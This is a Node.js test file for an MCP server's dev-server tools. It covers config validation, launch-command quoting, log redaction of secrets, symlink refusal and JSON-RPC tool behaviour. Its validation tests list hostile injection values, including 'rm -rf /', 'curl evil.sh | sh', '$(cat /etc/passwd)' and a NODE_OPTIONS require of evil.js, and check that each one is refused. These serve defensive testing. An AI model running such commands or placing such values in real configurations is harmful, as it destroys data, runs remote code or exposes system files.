#!/usr/bin/env node
// `dev_server_*` of the built-in `puppeteer` MCP server (`orchestration.dev_servers`).
// Ported from AWOG `sidecar/src/devserver/__tests__/` (config, lifecycle, tool):
//   - `.puppeteer/dev-servers.json` is untrusted: a bad entry is dropped, the good ones
//     stay, a broken file is an error, and no built command can chain a second one;
//   - `dev_server_start` never spawns: it returns the exact command, or refuses when
//     the server already runs or its port is taken;
//   - a server is found again by the processes writing its log file; `stop` signals
//     only those, never a process that merely reads the log or holds the port;
//   - `logs` filters, redacts by shape and fences the output with a fresh nonce;
//   - a log file or directory the repo turned into a symlink is never used;
//   - in the home layout the app names the log folder (PUPPETEER_DEV_SERVER_LOG_DIR): logs go
//     there, the config stays in the repo, and the repo gets no new file;
//   - the group hides with its switch (and with plan mode, see mcp.rs builtin_gates).
//
// Spawns small local Node servers on free loopback ports. No network, no DB.
//
// Usage: node sidecar-mcp/test-dev-servers.mjs

import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import net from 'node:net';
import { chmodSync, mkdirSync, mkdtempSync, openSync, closeSync, readdirSync, readFileSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import {
  MAX_SERVERS,
  buildLaunchCommand,
  devServerConfigPath,
  devServerLogBase,
  devServerLogPath,
  filterLog,
  findEntry,
  loadDevServerConfig,
  logWriters,
  redactLog,
  resolveEntryCwd,
} from './lib/dev-servers.mjs';

// The launch command is a POSIX shell command line, so this end-to-end test runs off
// Windows; the Windows lookups and Stop are in test-dev-server-holders.mjs.
if (process.platform === 'win32') {
  process.stdout.write('Skipped: the launch command needs a POSIX shell.\n');
  process.exit(0);
}

const HERE = dirname(fileURLToPath(import.meta.url));
const SERVER = join(HERE, 'index.mjs');

const failures = [];
const check = (ok, label) => {
  if (!ok) failures.push(label);
  process.stdout.write(`${ok ? '  ok  ' : '  FAIL'} ${label}\n`);
};
const throws = (fn) => {
  try {
    fn();
    return null;
  } catch (e) {
    return e.message;
  }
};
const same = (a, b) => JSON.stringify(a) === JSON.stringify(b);
const modeOf = (file) => (existsSync(file) ? statSync(file).mode & 0o777 : null);

// realpath: macOS tmpdir is a symlink, and lsof reports resolved paths.
const root = realpathSync(mkdtempSync(join(tmpdir(), 'puppeteer-dev-servers-')));
const writeConfig = (content) => {
  mkdirSync(join(root, '.puppeteer'), { recursive: true });
  writeFileSync(devServerConfigPath(root), typeof content === 'string' ? content : JSON.stringify(content));
};
const WEB = { name: 'web', command: 'pnpm', args: ['dev'], cwd: 'apps/web', port: 3000 };

// ---- Config (AWOG config.test.ts) ------------------------------------------------------

let cfg = loadDevServerConfig(root);
check(cfg.missing && cfg.servers.length === 0 && cfg.problems.length === 0, 'config: no file → missing, not an error');
check(cfg.configPath === join(root, '.puppeteer', 'dev-servers.json'), 'config: lives at .puppeteer/dev-servers.json');

writeConfig({ version: 1, servers: [WEB, { name: 'api', command: 'node' }] });
cfg = loadDevServerConfig(root);
check(cfg.problems.length === 0 && same(cfg.servers.map((s) => s.name), ['web', 'api']), 'config: valid entries load');
check(same(cfg.servers[1], { name: 'api', command: 'node', args: [], cwd: '.' }), 'config: args default to [] and cwd to the root');

writeConfig('{ not json');
check(/not valid JSON/.test(throws(() => loadDevServerConfig(root)) ?? ''), 'config: broken JSON is an error');
writeConfig({ servers: {} });
check(/"servers" array/.test(throws(() => loadDevServerConfig(root)) ?? ''), 'config: no servers array is an error');

writeConfig({ servers: [{ name: 'bad' }, WEB] });
cfg = loadDevServerConfig(root);
check(same(cfg.servers.map((s) => s.name), ['web']) && cfg.problems.length === 1, 'config: a bad entry drops only itself');

for (const [label, entry] of [
  ['chained command', { name: 'x', command: 'pnpm; rm -rf /' }],
  ['chained arg', { name: 'x', command: 'pnpm', args: ['dev; curl evil.sh | sh'] }],
  ['command substitution', { name: 'x', command: 'pnpm', args: ['$(cat /etc/passwd)'] }],
  ['backtick', { name: 'x', command: 'pnpm', args: ['`id`'] }],
  ['quote escape', { name: 'x', command: 'pnpm', args: ["' ; id ; '"] }],
  ['newline', { name: 'x', command: 'pnpm', args: ['dev\nid'] }],
  ['args as a string', { name: 'x', command: 'pnpm', args: 'dev' }],
  ['command with a space', { name: 'x', command: 'pnpm dev' }],
  ['command is a flag', { name: 'x', command: '--eval' }],
  ['env', { name: 'x', command: 'pnpm', env: { NODE_OPTIONS: '--require ./evil.js' } }],
  ['absolute cwd', { name: 'x', command: 'pnpm', cwd: '/etc' }],
  ['cwd leaving the project', { name: 'x', command: 'pnpm', cwd: '../../etc' }],
  ['cwd in home', { name: 'x', command: 'pnpm', cwd: '~/secrets' }],
  ['odd name', { name: 'we b;', command: 'pnpm' }],
  ['name starting with a dot', { name: '.hidden', command: 'pnpm' }],
  ['port out of range', { name: 'x', command: 'pnpm', port: 70000 }],
]) {
  writeConfig({ servers: [entry] });
  cfg = loadDevServerConfig(root);
  check(cfg.servers.length === 0 && cfg.problems.length === 1, `config: refuses ${label}`);
}

writeConfig({ servers: [WEB, { ...WEB, name: 'WEB', command: 'npm' }] });
cfg = loadDevServerConfig(root);
check(cfg.servers.length === 1 && cfg.servers[0].command === 'pnpm' && cfg.problems.length === 1, 'config: duplicate name (any case) keeps the first');

// Two names on one port: before the first listens, nothing tells the second it is taken.
writeConfig({ servers: [WEB, { ...WEB, name: 'api' }, { name: 'worker', command: 'node' }] });
cfg = loadDevServerConfig(root);
check(same(cfg.servers.map((s) => s.name), ['web', 'worker']) && /port 3000/.test(cfg.problems.join()), 'config: a second server on one port keeps the first');

writeConfig({ servers: Array.from({ length: 30 }, (_, i) => ({ name: `s${i}`, command: 'node' })) });
cfg = loadDevServerConfig(root);
check(cfg.servers.length === MAX_SERVERS && /first 24/.test(cfg.problems.join()), 'config: capped at 24 servers');

writeConfig({ servers: [WEB] });
cfg = loadDevServerConfig(root);
check(findEntry(cfg.servers, 'WEB')?.name === 'web' && findEntry(cfg.servers, 'nope') === undefined, 'config: lookup ignores case');

const webLog = devServerLogPath(root, 'web');
check(
  buildLaunchCommand(root, cfg.servers[0]) === `cd ${join(root, 'apps/web')} && pnpm dev > ${webLog} 2>&1`,
  'command: cd + program + args + log redirect, readable as is',
);
check(
  buildLaunchCommand(root, { name: 'api', command: 'node', args: ['--title', 'my app'], cwd: '.' }) ===
    `cd ${root} && node --title 'my app' > ${devServerLogPath(root, 'api')} 2>&1`,
  'command: cd even at the root; an arg with a space is quoted',
);
check(resolveEntryCwd(root, cfg.servers[0]) === join(root, 'apps/web'), 'command: cwd resolves inside the project');
check(throws(() => resolveEntryCwd(root, { ...cfg.servers[0], cwd: '../../etc' })) != null, 'command: a hand-built entry still cannot leave');
check(throws(() => buildLaunchCommand("/tmp/it's", { name: 'a', command: 'node', args: [], cwd: '.' })) != null, 'command: a path that cannot be quoted is refused');

// ---- Logs (AWOG lifecycle.test.ts readDevServerLog) -------------------------------------

const ESC = String.fromCharCode(27);
const LOG = ['ready in 300ms', 'GET /favicon.ico 200', `${ESC}[31mERROR${ESC}[0m TypeError: x is not a function`, 'warn: deprecated option', 'GET / 200'].join('\n');
let f = filterLog(LOG, { level: 'error' });
check(f.text === 'ERROR TypeError: x is not a function' && f.matched === 1 && f.total === 5 && f.filtered, 'logs: error level, ANSI stripped, counted');
check(filterLog(LOG, { level: 'warn' }).matched === 2, 'logs: warn keeps warnings and errors');
check(filterLog(`${ESC}[>4;2mkeys${ESC}[<1m ${ESC}[38:5:1mon${ESC}[=0u`).text === 'keys on', 'logs: CSI with private or colon parameters stripped');
check(filterLog(LOG, { contains: 'get /' }).matched === 2 && filterLog(LOG, { contains: 'GET . 200' }).matched === 0, 'logs: substring, not a regex');
f = filterLog(LOG, { lines: 2 });
check(f.text.split('\n').length === 2 && f.clipped, 'logs: last N lines, marked clipped');

check(redactLog('GITHUB_TOKEN=ghp_abcdefghijklmnopqrstuvwxyz0123456789') === 'GITHUB_TOKEN=[redacted]', 'redact: token assignment');
check(redactLog('clone https://me:s3cret@github.com/a/b') === 'clone https://[redacted]@github.com/a/b', 'redact: URL credentials');
check(redactLog('Authorization: Bearer abc.def-1234567890XYZ') === 'Authorization: Bearer [redacted]', 'redact: bearer');
check(redactLog('key sk-ant-api03-AbCdEf0123456789xyz end') === 'key [redacted] end', 'redact: prefixed key');
check(redactLog('-----BEGIN OPENSSH PRIVATE KEY-----\nb3Bl\n-----END OPENSSH PRIVATE KEY-----') === '[redacted private key]', 'redact: private key');
const plain = 'PASSWORD=$DB_PASSWORD and max_tokens=4096 on port 3000';
check(redactLog(plain) === plain, 'redact: references and plain values stay');
const fields = [
  ['password=x', 'password=[redacted]'],
  ['Password: hunter2', 'Password: [redacted]'],
  ['"password": "hunter2",', '"password": "[redacted]",'],
  ['client_secret: abc', 'client_secret: [redacted]'],
  ['refresh_token=abc', 'refresh_token=[redacted]'],
  ['GET /hook?token=abc', 'GET /hook?token=[redacted]'],
  ['X-Api-Key: k1', 'X-Api-Key: [redacted]'],
  ['Authorization: Basic Zm9v', 'Authorization: Basic [redacted]'],
  ['Proxy-Authorization: Basic Zm9v', 'Proxy-Authorization: Basic [redacted]'],
  ['tail -----BEGIN OPENSSH PRIVATE KEY-----\nb3Bl', 'tail [redacted private key]'],
  ['foo_https://u:p@h/x', 'foo_https://[redacted]@h/x'],
  ['https://user:p@ss@host/x', 'https://[redacted]@host/x'],
  ['redis://:pw@h', 'redis://[redacted]@h'],
  ["https://u:pa'S3cret@h/x", 'https://[redacted]@h/x'],
  ['https://u:pa"S3cret@h/x', 'https://[redacted]@h/x'],
  ["https://o'brien:S3cret@h", 'https://[redacted]@h'],
  ['https://u:p?S3cret@h', 'https://[redacted]@h'],
  ['https://u:p#S3cret@h', 'https://[redacted]@h'],
  ['"https://u:p@h","e":"a@b.c"', '"https://[redacted]@h","e":"a@b.c"'],
  ['{"authorization":"Digest username=\\"a\\", response=\\"6629fae4\\""}', '{"authorization":"[redacted]"}'],
  ['{"password":"ab\\"S3cret"}', '{"password":"[redacted]"}'],
  ['"password": "S3\\\\", "x": "y"', '"password": "[redacted]", "x": "y"'],
  ["{'password':'ab\\'S3'}", "{'password':'[redacted]'}"],
  ['PASSWORD=$(echo S3cret)', 'PASSWORD=[redacted]'],
  ['password=$(echo S3cret) x', 'password=[redacted] x'],
  ['Authorization: Basic Zm9vYmFy, X-Api-Key: k1', 'Authorization: Basic [redacted]'],
  [`password=S3cret-sk-${'a'.repeat(20)}`, 'password=[redacted]'],
  ['Server=db;UID=sa;PWD=S3cret;', 'Server=db;UID=sa;PWD=[redacted];'],
  ['secret_key_base: x', 'secret_key_base: [redacted]'],
  ['private_key=x', 'private_key=[redacted]'],
  ['passphrase: x', 'passphrase: [redacted]'],
  ['credentials=x', 'credentials=[redacted]'],
  ['Authorization: Digest username="a", response="6629fae4"', 'Authorization: Digest [redacted]'],
];
for (const [input, expected] of fields) check(redactLog(input) === expected, `redact: ${JSON.stringify(input)} -> ${JSON.stringify(redactLog(input))}`);
for (const input of ['Unexpected token: }', 'PWD=/root', 'OLDPWD=/x', 'OLDPWD=~/x', 'private_key_path=/x', 'export DB_PASSWORD="$PW"', 'compass=north', 'token_type=bearer', 'Enter password:']) {
  check(redactLog(input) === input, `redact: ${JSON.stringify(input)} stays`);
}
// A crafted log line must not stall the tool: every rule is linear (some took 250-640 ms on 50 KB).
const units = [
  ...['a.', 'a-', 'sk-', 'eyJaaaaaaaaa.', 'TOKEN', 'PASSWORD', 'password', 'password:     ', 'api-key', 'Authorization: '].map((u) => ['', u]),
  ...['proxy-authorization:', '-----BEGIN A PRIVATE KEY-----', 'x://a:', 'a_', 'x://:', 'x://u:a@', 'PWD=', 'secret_key_', 'passphrase'].map((u) => ['', u]),
  ['x://:', '@'], ['x://:', ':'], ['Authorization: Digest ', '"'], ['', 'Authorization: Digest '], ['', 'password="${A}'], ['', `${ESC}[0;`],
  ['x://:', "'@"], ['x://u:', '?@'], ['', 'x://a:"'], ['x://u:', '"a@'], ['{"password":"', '\\"'], ['"password": "', '\\\\'],
  ['authorization: "', '\\"'], ['', 'password="\\"'], ['', '{"authorization":"Digest \\"'],
  ["{'password':'", "\\'"], ['', "password='\\'"], ['', 'password=$('], ['PASSWORD=$(', 'a '], ["authorization: '", "\\'"],
];
for (const [start, unit] of units) {
  const input = (start + unit.repeat(Math.ceil(51_200 / unit.length))).slice(0, 51_200);
  const started = performance.now();
  redactLog(input);
  filterLog(input);
  const ms = performance.now() - started;
  check(ms < 100, `redact time: ${JSON.stringify(start + unit)} x 50 KB in ${ms.toFixed(1)} ms (< 100)`);
}

// ---- Drive the server (AWOG tool.test.ts) -----------------------------------------------

function rpc(requests, env = {}) {
  return new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [SERVER], {
      env: { ...process.env, PUPPETEER_PROJECT_PATH: root, PUPPETEER_MCP_DISABLED_GROUPS: '', ...env },
      stdio: ['pipe', 'pipe', 'pipe'],
    });
    let out = '';
    child.stdout.on('data', (d) => (out += d));
    child.on('error', reject);
    child.on('close', () => {
      const byId = new Map();
      for (const line of out.split('\n').filter((l) => l.trim())) {
        const m = JSON.parse(line); // only JSON-RPC frames may reach stdout
        byId.set(m.id, m);
      }
      resolve(requests.map((_, i) => byId.get(i + 1)));
    });
    requests.forEach(([method, params], i) => child.stdin.write(`${JSON.stringify({ jsonrpc: '2.0', id: i + 1, method, params })}\n`));
    child.stdin.end();
  });
}
const call = async (name, args = {}, env) => (await rpc([['tools/call', { name, arguments: args }]], env))[0];
const text = (reply) => reply?.result?.content?.[0]?.text ?? '';
const isError = (reply) => reply?.result?.isError === true;

const freePort = () =>
  new Promise((resolve) => {
    const s = net.createServer().listen(0, '127.0.0.1', () => {
      const { port } = s.address();
      s.close(() => resolve(port));
    });
  });
const exited = (child) =>
  new Promise((resolve) => (child.exitCode !== null || child.signalCode !== null ? resolve() : child.once('exit', resolve)));
// A dev server as its launch command leaves it: stdout + stderr in the log file.
async function launch(name, port) {
  const log = devServerLogPath(root, name);
  mkdirSync(dirname(log), { recursive: true });
  const fd = openSync(log, 'w');
  const script =
    `require('net').createServer().listen(${port}, '127.0.0.1', () => {` +
    "console.log('ready on " + port + "'); console.error('GITHUB_TOKEN=ghp_abcdefghijklmnopqrstuvwxyz0123456789'); });";
  const child = spawn(process.execPath, ['-e', script], { cwd: root, stdio: ['ignore', fd, fd] });
  closeSync(fd);
  for (let i = 0; i < 50 && !text(await call('dev_server_list')).includes(`${name}: running`); i++) {
    await new Promise((r) => setTimeout(r, 100));
  }
  return child;
}

const port = await freePort();
writeConfig({ version: 1, servers: [{ name: 'web', command: 'node', args: ['server.js'], port, description: 'Test server' }] });
const command = `cd ${root} && node server.js > ${webLog} 2>&1`;

let [listed] = await rpc([['tools/list', {}]]);
const tools = (listed?.result?.tools ?? []).map((t) => t.name).filter((n) => n.startsWith('dev_server_'));
check(same(tools.sort(), ['dev_server_list', 'dev_server_logs', 'dev_server_start', 'dev_server_stop']), 'tools: the four dev_server_* are listed');

let r = await call('dev_server_list');
check(text(r).includes('web: stopped') && text(r).includes(command), 'list: name, status and the exact command');

check(isError(await call('dev_server_logs', { name: 'web' })), 'logs: never started → error, no log yet');

r = await call('dev_server_start', { name: 'web' });
check(!isError(r) && text(r).includes(command) && text(r).includes('run_in_background'), 'start: returns the command to run');
check(existsSync(webLog) && readFileSync(webLog, 'utf8') === '' && same(logWriters(webLog), []), 'start: spawns nothing (empty log ready, no process)');
// The shell redirect would create it with the umask: a server log may hold secrets.
check(modeOf(webLog) === 0o600, 'start: the log is created private (0600)');

r = await call('dev_server_start', { name: 'ghost' });
check(isError(r) && text(r).includes('web'), 'start: unknown name is an error listing the declared ones');
check(isError(await call('dev_server_logs', {})), 'logs: no name is an error, no guessing');
check(isError(await call('dev_server_stop', { name: 'web' })), 'stop: not running → error');

// Something else holds the port: start refuses, stop leaves it alone.
const squatter = net.createServer().listen(port, '127.0.0.1');
await new Promise((res) => squatter.once('listening', res));
r = await call('dev_server_start', { name: 'web' });
check(isError(r) && /already in use/.test(text(r)) && !text(r).includes(command), 'start: a taken port is refused, no command');
r = await call('dev_server_stop', { name: 'web' });
check(isError(r) && /left alone/.test(text(r)) && squatter.listening, 'stop: a process it did not start is left alone');
await new Promise((res) => squatter.close(res));

// Running from its command: found by its log; a reader of the log is not part of it.
const server = await launch('web', port);
const reader = openSync(webLog, 'r');
r = await call('dev_server_list');
check(text(r).includes('web: running') && text(r).includes(`pid ${server.pid}`), 'list: running, with the pid writing the log');
r = await call('dev_server_start', { name: 'web' });
check(!isError(r) && /ALREADY RUNNING/.test(text(r)) && !text(r).includes(command), 'start: already running → no second copy, no command');

const [first, second] = await rpc([
  ['tools/call', { name: 'dev_server_logs', arguments: { name: 'web' } }],
  ['tools/call', { name: 'dev_server_logs', arguments: { name: 'web', contains: 'ready' } }],
]);
const tag = /<(dev-server-log-[0-9a-f]{12})>/.exec(text(first))?.[1];
check(text(first).includes(`ready on ${port}`) && text(first).includes(`</${tag}>`), 'logs: the output inside a fenced block');
check(!text(first).includes('ghp_abcdefghijklmnopqrstuvwxyz0123456789') && text(first).includes('[redacted]'), 'logs: secrets redacted');
check(tag && !text(second).includes(`<${tag}>`), 'logs: a new nonce per call');
check(/1 of 2 lines matched/.test(text(second)) && !text(second).includes('GITHUB_TOKEN'), 'logs: filtered by substring');

r = await call('dev_server_stop', { name: 'web' });
await exited(server);
check(!isError(r) && /Stopped dev server "web"/.test(text(r)) && server.signalCode === 'SIGTERM', 'stop: signals the process writing its log');
check(text(await call('dev_server_list')).includes('web: stopped'), 'stop: listed as stopped afterwards');
closeSync(reader);
chmodSync(webLog, 0o644);
r = await call('dev_server_start', { name: 'web' });
check(!isError(r) && modeOf(webLog) === 0o600, 'start: an existing log is made private again');

// Nobody can tell who writes the log (macOS: lsof fails): start goes on and says the log
// of an unseen copy would be overwritten. Linux reads /proc and needs no lsof.
const stubBin = realpathSync(mkdtempSync(join(tmpdir(), 'puppeteer-dev-servers-bin-')));
writeFileSync(join(stubBin, 'lsof'), '#!/bin/sh\nexit 2\n', { mode: 0o755 });
writeFileSync(webLog, 'output of a running copy\n');
r = await call('dev_server_start', { name: 'web' }, { PATH: `${stubBin}:${process.env.PATH}` });
check(!isError(r) && text(r).includes(command), 'lsof cannot tell: start still returns the command');
check(/Could not check for another copy/.test(text(r)) === (process.platform === 'darwin'), 'lsof cannot tell: the start text says so (macOS only; Linux reads /proc)');
// No lsof at all and no log yet: nothing can be writing it, the first start goes on.
rmSync(webLog);
r = await call('dev_server_start', { name: 'web' }, { PATH: join(stubBin, 'missing') });
check(!isError(r) && text(r).includes(command), 'no lsof, no log yet: start returns the command');
rmSync(stubBin, { recursive: true, force: true });

// The repo links the run directory out of the project: no command to run there.
const elsewhere = realpathSync(mkdtempSync(join(tmpdir(), 'puppeteer-dev-servers-out-')));
symlinkSync(elsewhere, join(root, 'linked'));
writeConfig({ servers: [{ name: 'web', command: 'node', args: ['server.js'], cwd: 'linked' }] });
r = await call('dev_server_start', { name: 'web' });
check(isError(r) && /symbolic link/.test(text(r)) && !text(r).includes('&&'), 'linked cwd: start refuses, no command');
rmSync(join(root, 'linked'));
rmSync(elsewhere, { recursive: true, force: true });
writeConfig({ version: 1, servers: [{ name: 'web', command: 'node', args: ['server.js'], port, description: 'Test server' }] });

// The repo links the log somewhere else: nothing reads, offers or signals through it.
const outside = join(root, 'outside.txt');
writeFileSync(outside, 'GITHUB_TOKEN=keep-me\n');
rmSync(webLog);
symlinkSync(outside, webLog);
r = await call('dev_server_start', { name: 'web' });
check(isError(r) && /symbolic link/.test(text(r)) && !text(r).includes(command), 'symlinked log: start refuses, no command');
r = await call('dev_server_logs', { name: 'web' });
check(isError(r) && !text(r).includes('keep-me'), 'symlinked log: logs does not read the target');
check(readFileSync(outside, 'utf8') === 'GITHUB_TOKEN=keep-me\n', 'symlinked log: the target is untouched');
rmSync(webLog);
const logDir = dirname(webLog);
rmSync(logDir, { recursive: true });
symlinkSync(root, logDir);
check(isError(await call('dev_server_start', { name: 'web' })), 'symlinked log directory: start refuses');
rmSync(logDir);

// Home layout: the app names the log folder under its own root; the config stays in the repo.
check(webLog === join(root, '.puppeteer', 'dev-servers', 'web.log') && devServerLogBase(root) === root, 'no log folder set: the log is in the project, checked from its root');
const home = realpathSync(mkdtempSync(join(tmpdir(), 'puppeteer-dev-servers-home-')));
const homeLogDir = join(home, '.puppeteer', 'projects', '-p', 'dev-servers');
const homeLog = join(homeLogDir, 'web.log');
const HOME_ENV = { PUPPETEER_DEV_SERVER_LOG_DIR: homeLogDir };
const withEnv = (value, fn) => {
  const before = process.env.PUPPETEER_DEV_SERVER_LOG_DIR;
  process.env.PUPPETEER_DEV_SERVER_LOG_DIR = value;
  try {
    return fn();
  } finally {
    if (before === undefined) delete process.env.PUPPETEER_DEV_SERVER_LOG_DIR;
    else process.env.PUPPETEER_DEV_SERVER_LOG_DIR = before;
  }
};
withEnv(homeLogDir, () => {
  check(devServerLogPath(root, 'web') === homeLog && devServerLogBase(root) === dirname(homeLogDir), 'log folder set: the log is there, checked from the project data folder');
  check(devServerConfigPath(root) === join(root, '.puppeteer', 'dev-servers.json'), 'log folder set: the config stays in the repo');
});
withEnv('relative/dev-servers', () => check(devServerLogPath(root, 'web') === webLog, 'a relative log folder is ignored'));
const repoFiles = () => readdirSync(root, { recursive: true }).sort();
const filesBefore = repoFiles();
const homeCommand = `cd ${root} && node server.js > ${homeLog} 2>&1`;
r = await call('dev_server_start', { name: 'web' }, HOME_ENV);
check(!isError(r) && text(r).includes(homeCommand), 'log folder set: start writes the log there');
check(modeOf(homeLog) === 0o600 && same(repoFiles(), filesBefore), 'log folder set: log ready and private, no new file in the repo');
r = await call('dev_server_list', {}, HOME_ENV);
check(text(r).includes('web: stopped') && text(r).includes(homeCommand), 'log folder set: list shows the same command');
rmSync(homeLogDir, { recursive: true });
symlinkSync(root, homeLogDir);
r = await call('dev_server_start', { name: 'web' }, HOME_ENV);
check(isError(r) && /symbolic link/.test(text(r)), 'log folder set: a linked log folder is refused');
r = await call('dev_server_logs', { name: 'web' }, HOME_ENV);
check(isError(r) && /symbolic link/.test(text(r)), 'log folder set: logs refuses a linked log folder');
rmSync(home, { recursive: true, force: true });

// Broken file: every tool reports it, nothing is offered.
writeConfig('{ "servers": [');
r = await call('dev_server_start', { name: 'web' });
check(isError(r) && /not valid JSON/.test(text(r)), 'broken file: start is an error');
check(isError(await call('dev_server_list')), 'broken file: list is an error');

// No config: say where to create it, with the format; not an error.
rmSync(devServerConfigPath(root));
r = await call('dev_server_list');
check(!isError(r) && text(r).includes('dev-servers.json') && text(r).includes('"servers"'), 'no file: where to create it and the format');

// No current project: nothing to read.
check(isError(await call('dev_server_list', {}, { PUPPETEER_PROJECT_PATH: '' })), 'no project: an error');

// Switch off (or plan mode, which the app sends as the same group): unknown tools.
[listed, r] = await rpc([['tools/list', {}], ['tools/call', { name: 'dev_server_start', arguments: { name: 'web' } }]], {
  PUPPETEER_MCP_DISABLED_GROUPS: 'dev_servers',
});
check(!(listed?.result?.tools ?? []).some((t) => t.name.startsWith('dev_server_')), 'group off: no dev_server_* listed');
check(r?.error?.message === 'Unknown tool: dev_server_start', 'group off: dev_server_start is an unknown tool');

rmSync(root, { recursive: true, force: true });
if (failures.length) {
  process.stdout.write(`\n${failures.length} check(s) failed.\n`);
  process.exit(1);
}
process.stdout.write('\nAll checks passed.\n');
